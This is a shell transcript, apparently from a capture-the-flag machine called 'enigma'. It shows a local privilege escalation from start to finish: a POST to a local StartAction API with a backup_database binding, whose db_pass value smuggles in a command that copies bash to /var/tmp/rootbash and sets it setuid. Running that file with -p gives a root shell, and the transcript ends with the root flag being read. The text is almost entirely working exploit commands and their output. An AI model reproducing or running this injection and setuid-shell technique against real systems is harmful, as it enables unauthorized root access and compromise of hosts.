haris@enigma:~$ curl -s -X POST http://127.0.0.1:1337/api/StartAction \
-H "Content-Type: application/json" \
-d @- << 'EOF'
{
  "bindingId": "backup_database",
  "arguments": [
    {"name": "db_user", "value": "x"},
    {"name": "db_pass", "value": "x'; cp /bin/bash /var/tmp/rootbash && chmod +s /var/tmp/rootbash; #"},
    {"name": "db_name", "value": "x"}
  ]
}
EOF
{"executionTrackingId":"ef7e6445-49cb-4dd5-bd00-aa85e261bd58"}
haris@enigma:~$ ls /var/tmp
rootbash
roundcube.roundcube.2026-05-26-10.49.mysql.8kNTfp
systemd-private-fa0b140aae624e5e8b975201b0780bfd-dovecot.service-mNPwS6
systemd-private-fa0b140aae624e5e8b975201b0780bfd-fwupd.service-QppKbZ
systemd-private-fa0b140aae624e5e8b975201b0780bfd-ModemManager.service-3gLgK5
systemd-private-fa0b140aae624e5e8b975201b0780bfd-polkit.service-CfTbWa
systemd-private-fa0b140aae624e5e8b975201b0780bfd-systemd-logind.service-vyfGKf
systemd-private-fa0b140aae624e5e8b975201b0780bfd-systemd-resolved.service-WmVc7y
systemd-private-fa0b140aae624e5e8b975201b0780bfd-systemd-timesyncd.service-ss39h0
systemd-private-fa0b140aae624e5e8b975201b0780bfd-upower.service-QcG329
haris@enigma:~$
haris@enigma:~$ /var/tmp/rootbash -p
rootbash-5.2# cat /root/root.txt
ffef4c1b0511dd5610e3929fb92ca464
rootbash-5.2#

```
